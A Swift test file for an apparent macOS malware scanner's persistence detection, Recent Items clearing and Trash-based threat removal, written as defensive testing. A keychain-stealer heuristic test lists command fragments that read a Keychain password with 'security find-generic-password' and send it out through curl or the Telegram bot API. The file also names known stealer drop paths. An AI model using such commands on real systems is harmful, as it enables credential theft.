        private var counts: [RecentItemsList: Int]
        private var asked: [[RecentItemsList]] = []
        let stuck: Set<RecentItemsList>

        init(_ counts: [RecentItemsList: Int], stuck: Set<RecentItemsList> = []) {
            self.counts = counts
            self.stuck = stuck
        }

        var cleared: [[RecentItemsList]] { lock.withLock { asked } }

        var items: PersistenceScanner.RecentItems {
            PersistenceScanner.RecentItems(
                count: { self.lock.withLock { self.counts } },
                clear: { lists in
                    self.lock.withLock {
                        self.asked.append(lists)
                        for list in lists where !self.stuck.contains(list) && self.counts[list] != nil {
                            self.counts[list] = 0
                        }
                    }
                })
        }
    }

    /// Clearing the Recent Items clears only the lists asked for and reports each one it emptied with the items it held
    /// before: an empty list as emptied with none, but never a list it could not read or one still holding items
    /// afterwards. Nothing goes to the Trash (spec 012, R2, R4).
    @Test func clearingRecentItemsClearsOnlyTheListsAskedForAndChecksThem() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let log = Log()
        // Servers holds 5, Applications none, Documents 4 that will not go; nothing else can be read.
        let lists = RecentLists([.servers: 5, .applications: 0, .documents: 4], stuck: [.documents])
        let unreadable = RecentLists([.servers: 2])

        let cleared = await Self.scanner(roots, log: log, recentItems: lists.items)
            .clearRecentItems([.servers, .applications, .documents])
        let unreadableCleared = await Self.scanner(roots, log: log, recentItems: unreadable.items)
            .clearRecentItems([.documents])

        #expect(lists.cleared == [[.servers, .applications, .documents]])
        #expect(cleared == [.servers: 5, .applications: 0])
        #expect(unreadable.cleared == [[.documents]])
        #expect(unreadableCleared.isEmpty)
        #expect(log.trashed.isEmpty)
    }

    // MARK: - Removing threats

    /// A threat's name and what Remove did with it.
    private static func describe(_ outcome: ThreatRemovalOutcome, of threats: [PersistenceItem]) -> String {
        let name = threats.first { $0.id == outcome.threatID }?.name ?? "?"
        return "\(name)|\(outcome.status)"
    }

    /// Remove moves each threat's file to the Trash and deletes nothing: a launch item's plist rather than its
    /// program, a Chrome extension's whole folder, and the file itself for the others. A crontab and a file that is
    /// gone stay where they are.
    @Test func removeMovesEachThreatsFileToTheTrash() async throws {
        let folder = try TemporaryFolder()
        let fixture = try Self.persistenceFixture(folder)
        let log = Log()
        let scanner = Self.scanner(
            fixture.roots, log: log, processes: fixture.processes, signatures: Self.fixtureSignatures)
        let threats = await scanner.scanAllPersistenceItems { _ in }.filter(\.isSuspicious)

        let outcomes = await scanner.removeThreats(threats)

        #expect(
            log.trashed.map { Self.relative($0.path, in: folder) } == [
                "bin/bad", "drops/.amos", "home/Library/LaunchAgents/com.evil.dyld.plist",
                "Library/LaunchAgents/com.tmp.agent.plist", "Library/LaunchDaemons/com.shell.daemon.plist",
                "Library/LaunchDaemons/com.bad.daemon.plist",
                "home/Library/Application Support/Google/Chrome/Default/Extensions/abcdef", "home/Downloads/x.sh",
            ])
        #expect(
            outcomes.map { Self.describe($0, of: threats) } == [
                "Evil|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.noFile)", "Bad|removed",
                "Trojan.MacOS.AMOS.Stealer|removed", "com.evil.dyld|removed", "com.tmp.agent|removed",
                "com.shell.daemon|removed", "com.bad.daemon|removed",
                "Cronjob: crontab|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.editByHand)",
                "Chrome Extension: Evil|removed", "x.sh|removed",
            ])
        for kept in ["bin/tool", "bin/sh", "bin/bad", "crontab", "drops/.amos", "home/Downloads/x.sh"] {
            #expect(FileManager.default.fileExists(atPath: folder.url.appendingPathComponent(kept).path), "\(kept)")
        }
    }

    /// Remove leaves alone, and says why, an app's file in either applications folder, also when a link leads there,
    /// a crontab and a file of the cron tabs, a threat that names no file or whose file is gone, and a file the safety
    /// policy protects.
    @Test func removeLeavesAloneWhatItMustNotTouch() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let paths = [
            try folder.file("Applications/T.app/Contents/MacOS/T", bytes: 10).path,
            try folder.file("home/Applications/U.app/Contents/MacOS/U", bytes: 10).path,
            try folder.file("crontab", bytes: 10).path,
            try folder.file("cron/tabs/me", bytes: 10).path,
            try folder.file("Clarify.app/Contents/MacOS/Clarify", bytes: 10).path,
        ]
        try FileManager.default.createSymbolicLink(
            at: folder.url.appendingPathComponent("home/apps"),
            withDestinationURL: folder.url.appendingPathComponent("Applications"))
        let linked = folder.url.appendingPathComponent("home/apps/T.app/Contents/MacOS/T").path
        let threats =
            zip(["T", "U", "crontab", "me", "Clarify", "Linked"], paths + [linked]).map { name, path in
                PersistenceItem(name: name, location: .loginItem, executablePath: path, isSuspicious: true, reason: "x")
            } + [
                PersistenceItem(
                    name: "Nameless", location: .loginItem, executablePath: "Detected macOS threat", isSuspicious: true,
                    reason: "x"),
                PersistenceItem(
                    name: "None", location: .loginItem, executablePath: nil, isSuspicious: true, reason: "x"),
                PersistenceItem(
                    name: "Gone", location: .loginItem, executablePath: folder.url.appendingPathComponent("gone").path,
                    isSuspicious: true, reason: "x"),
            ]
        let log = Log()

        let outcomes = await Self.scanner(roots, log: log).removeThreats(threats)

        #expect(log.trashed.isEmpty)
        #expect(
            outcomes.map { Self.describe($0, of: threats) } == [
                "T|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.application)",
                "U|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.application)",
                "crontab|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.editByHand)",
                "me|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.editByHand)",
                "Clarify|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.protectedLocation)",
                "Linked|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.application)",
                "Nameless|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.noFile)",
                "None|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.noFile)",
                "Gone|refused(ClarifyDomain.ThreatRemovalOutcome.Refusal.noFile)",
            ])
        for path in paths {
            #expect(FileManager.default.fileExists(atPath: path), "\(path)")
        }
    }

    /// Two threats that name one file, a drop path reached through a link and two flagged versions of one Chrome
    /// extension, move it once, and both report it removed.
    @Test func twoThreatsOnOneFileMoveItOnceAndBothLeave() async throws {
        let folder = try TemporaryFolder()
        try folder.file("drops/.amos", bytes: 10)
        try FileManager.default.createSymbolicLink(
            at: folder.url.appendingPathComponent("alias"),
            withDestinationURL: folder.url.appendingPathComponent("drops"))
        let roots = try Self.roots(
            in: folder,
            dropPaths: [
                (folder.url.appendingPathComponent("drops/.amos").path, "Trojan.MacOS.AMOS.Stealer"),
                (folder.url.appendingPathComponent("alias/.amos").path, "Trojan.MacOS.AMOS.Stealer"),
            ])
        let extensions = "home/Library/Application Support/Google/Chrome/Default/Extensions"
        for version in ["1.0", "2.0"] {
            try Self.text(
                folder, "\(extensions)/abcdef/\(version)/manifest.json",
                #"{"name":"Evil","permissions":["cookies","webRequestBlocking","<all_urls>"]}"#)
        }
        let log = Log()
        let scanner = Self.scanner(roots, log: log)
        let threats = await scanner.scanAllPersistenceItems { _ in }.filter(\.isSuspicious)

        let outcomes = await scanner.removeThreats(threats)

        #expect(
            log.trashed.map { Self.relative($0.path, in: folder) } == [
                "drops/.amos", "home/Library/Application Support/Google/Chrome/Default/Extensions/abcdef",
            ])
        #expect(threats.count == 4)
        #expect(outcomes.map(\.status) == Array(repeating: .removed, count: 4))
    }

    /// A drop path that is a link moves the link itself, so a later threat inside the link's target is still moved:
    /// what Remove remembers is the entry it moved, not where a link pointed.
    @Test func aLinkMovedForOneThreatLeavesItsTargetToTheNext() async throws {
        let folder = try TemporaryFolder()
        let payload = try folder.file("real/payload.sh", bytes: 10)
        try FileManager.default.createSymbolicLink(
            at: folder.url.appendingPathComponent("link"), withDestinationURL: folder.url.appendingPathComponent("real")
        )
        let roots = try Self.roots(
            in: folder,
            dropPaths: [
                (folder.url.appendingPathComponent("link").path, "Trojan.MacOS.Link"),
                (payload.path, "Trojan.MacOS.Payload"),
            ])
        let log = Log()
        let scanner = Self.scanner(roots, log: log)
        let threats = await scanner.scanAllPersistenceItems { _ in }.filter(\.isSuspicious)

        let outcomes = await scanner.removeThreats(threats)

        #expect(log.trashed.map { Self.relative($0.path, in: folder) } == ["link", "real/payload.sh"])
        #expect(outcomes.map(\.status) == [.removed, .removed])
    }

    /// Each threat's entry is worked out before anything moves: a threat inside a folder an earlier one moved, its
    /// path going through a link to that folder, counts as removed with the folder rather than as missing (spec 011,
    /// R2). The Trash here moves into the temporary folder for real, so the link dangles once its target went.
    @Test func aThreatInsideAFolderMovedEarlierCountsAsRemoved() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let payload = try folder.file("real/payload.sh", bytes: 10)
        let real = payload.deletingLastPathComponent()
        let via = folder.url.appendingPathComponent("via")
        try FileManager.default.createSymbolicLink(at: via, withDestinationURL: real)
        let bin = try folder.file("Trash/.keep", bytes: 1).deletingLastPathComponent()
        let threats = [real, via.appendingPathComponent("payload.sh")].map {
            PersistenceItem(
                name: $0.lastPathComponent, location: .loginItem, executablePath: $0.path, isSuspicious: true,
                reason: "x")
        }
        let log = Log()
        let scanner = PersistenceScanner(
            roots: roots, runningProcesses: { [] },
            trash: { url in
                try log.trash(url)
                try FileManager.default.moveItem(at: url, to: bin.appendingPathComponent(url.lastPathComponent))
            },
            recentItems: PersistenceScanner.RecentItems(count: { [:] }, clear: { log.clear($0) }),
            verifySignature: { _ in (false, false, nil) }, locateApp: { _ in nil })

        let outcomes = await scanner.removeThreats(threats)

        #expect(outcomes.map(\.status) == [.removed, .removed])
        #expect(log.trashed.map { Self.relative($0.path, in: folder) } == ["real"])
    }

    /// A move the Trash refuses leaves the file where it was and reports why: no permission, or another failure.
    @Test func aMoveTheTrashRefusesLeavesTheFile() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        let locked = try folder.file("home/Downloads/locked.sh", bytes: 10)
        let broken = try folder.file("home/Downloads/broken.sh", bytes: 10)
        let threats = [locked, broken].map {
            PersistenceItem(
                name: $0.lastPathComponent, location: .loginItem, executablePath: $0.path, isSuspicious: true,
                reason: "x")
        }
        let log = Log(failures: [
            "locked.sh": NSError(domain: NSCocoaErrorDomain, code: NSFileWriteNoPermissionError),
            "broken.sh": NSError(domain: NSCocoaErrorDomain, code: NSFileWriteUnknownError),
        ])

        let outcomes = await Self.scanner(roots, log: log).removeThreats(threats)

        #expect(
            outcomes.map { Self.describe($0, of: threats) } == [
                "locked.sh|failed(ClarifyDomain.ThreatRemovalOutcome.Failure.noPermission)",
                "broken.sh|failed(ClarifyDomain.ThreatRemovalOutcome.Failure.other)",
            ])
        #expect(FileManager.default.fileExists(atPath: locked.path))
        #expect(FileManager.default.fileExists(atPath: broken.path))
    }

    // MARK: - Helpers

    /// Temporary and hidden paths, as the processes and the launch items check them.
    @Test(arguments: [
        ("/tmp/x", true), ("/private/tmp/x", true), ("/var/tmp/x", true), ("/Users/a/.hidden/x", true),
        ("/tmpx/y", false), ("/private/var/tmp", false), ("/Users/a/.hiddenx/y", false), ("/Applications/A.app", false),
    ])
    func temporaryOrHiddenPaths(_ path: String, _ expected: Bool) {
        #expect(PersistenceScanner.isTemporaryOrHiddenPath(path) == expected)
    }

    /// A Keychain stealer reads a password and sends it through Telegram or curl -f.
    @Test(arguments: [
        ("security find-generic-password x; curl -f y", true),
        ("security find-generic-password x; api.telegram.org/bot1", true),
        ("security find-generic-password x", false), ("curl -f y; api.telegram.org/bot1", false),
    ])
    func keychainStealers(_ text: String, _ expected: Bool) {
        #expect(PersistenceScanner.looksLikeKeychainStealer(text) == expected)
    }

    // MARK: - Defaults

    /// The app's scanner reads this Mac's folders, as it did, and the URLs built from them are those it wrote out.
    @Test func theScannerReadsTodaysFolders() async {
        let roots = await PersistenceScanner().roots
        #expect(roots.home == FileManager.default.homeDirectoryForCurrentUser)
        #expect(roots.library == URL(fileURLWithPath: "/Library"))
        #expect(roots.applications == URL(fileURLWithPath: "/Applications"))
        #expect(roots.cronPaths == ["/etc/crontab", "/usr/lib/cron/tabs"])
        #expect(
            roots.malwareDropPaths.map { "\($0.path)|\($0.threatName)" } == [
                "/tmp/.amos|Trojan.MacOS.AMOS.Stealer", "/private/tmp/.amos|Trojan.MacOS.AMOS.Stealer",
                "/tmp/osalogging|Trojan.MacOS.MacStealer",
                "/Library/Application Support/MacMechanic|Adware.MacOS.MacMechanic",
                "/Library/Application Support/AdvancedMacCleaner|Adware.MacOS.AdvancedMacCleaner",
                "/Library/LaunchAgents/com.pcv.hlpramc.plist|Adware.MacOS.Bundlore",
                "/Users/Shared/.cloudchat|Trojan.MacOS.CloudChat", "/private/var/tmp/.cuckoo|Spyware.MacOS.Cuckoo",
            ])
        for name in [
            "LaunchAgents", "LaunchDaemons", "PrivilegedHelperTools", "Application Support",
            "Preferences/SystemConfiguration/com.apple.airport.preferences.plist",
        ] {
            #expect(roots.library.appendingPathComponent(name) == URL(fileURLWithPath: "/Library/" + name))
        }
    }

    // MARK: - A cancelled scan

    /// A deep scan cancelled while it checks the apps' signatures walks no folder: it counts no file and finds the
    /// tampered app alone, where the same folders also give the script (spec 014, R1.d).
    @Test func aDeepScanCancelledDuringTheSignatureCheckWalksNoFolder() async throws {
        let folder = try TemporaryFolder()
        let roots = try Self.roots(in: folder)
        try Self.plist(
            folder, "home/Applications/T.app/Contents/Info.plist",
            ["CFBundleExecutable": "T", "CFBundleIdentifier": "com.test.t"])
        try folder.file("home/Applications/T.app/Contents/MacOS/T", bytes: 100)
        try Self.text(folder, "home/Downloads/x.sh", Self.stealer)
        func scanner(cancelling: Bool) -> PersistenceScanner {
            PersistenceScanner(
                roots: roots, runningProcesses: { [] }, trash: { _ in },
                recentItems: PersistenceScanner.RecentItems(count: { [:] }, clear: { _ in }),
                verifySignature: { _ in
                    if cancelling { withUnsafeCurrentTask { $0?.cancel() } }
                    return (true, false, nil)
                }, locateApp: { _ in nil })
        }

        let found = await scanner(cancelling: false).scanDeepMalwareFiles { _, _ in }
        let cancelled = await Task { await scanner(cancelling: true).scanDeepMalwareFiles { _, _ in } }.value

        #expect(found.scannedFilesCount == 3)
        #expect(found.threats.map(\.name) == ["T.app", "x.sh"])
        #expect(cancelled.scannedFilesCount == 0)
        #expect(cancelled.threats.map(\.name) == ["T.app"])
    }

    /// An audit cancelled while it lists the running processes audits no layer: it gives no item, where the same
    /// folders give every layer's (spec 014, R1.e).
    @Test func anAuditCancelledWhileListingProcessesAuditsNothing() async throws {
        let folder = try TemporaryFolder()
        let fixture = try Self.persistenceFixture(folder)
        let (roots, processes, signatures) = (fixture.roots, fixture.processes, Self.fixtureSignatures)
        func scanner(cancelling: Bool) -> PersistenceScanner {
            PersistenceScanner(
                roots: roots,
                runningProcesses: {
                    if cancelling { withUnsafeCurrentTask { $0?.cancel() } }
                    return processes
                },
                trash: { _ in }, recentItems: PersistenceScanner.RecentItems(count: { [:] }, clear: { _ in }),
                verifySignature: { path in
                    signatures.first { path.hasSuffix($0.key) }?.value ?? (false, false, nil)
                }, locateApp: { _ in nil })
        }

        let found = await scanner(cancelling: false).scanAllPersistenceItems { _ in }
        let cancelled = await Task { await scanner(cancelling: true).scanAllPersistenceItems { _ in } }.value

        #expect(found.count == 11)
        #expect(cancelled.isEmpty)
    }

    /// A Downloads file is read only for what the stealer heuristics check: a script or a file with no extension, under
    /// 512 KiB. Spec 018's 50 MiB bound was for the hash Clarify no longer computes (spec 020, R4.a).
    @Test func aPayloadIsReadOnlyForTheStealerHeuristics() {
        let kibibyte: Int64 = 1_024

        #expect(LaunchItemAuditor.inspectsPayload(extension: "sh", size: 2_000))
        #expect(!LaunchItemAuditor.inspectsPayload(extension: "sh", size: 600 * kibibyte))
        #expect(LaunchItemAuditor.inspectsPayload(extension: "bin", size: 511 * kibibyte))
        #expect(!LaunchItemAuditor.inspectsPayload(extension: "bin", size: 10_240 * kibibyte))
        #expect(LaunchItemAuditor.inspectsPayload(extension: "", size: 100 * kibibyte))
        #expect(!LaunchItemAuditor.inspectsPayload(extension: "", size: 1_024 * kibibyte))
        #expect(!LaunchItemAuditor.inspectsPayload(extension: "txt", size: 2_000))
    }
}
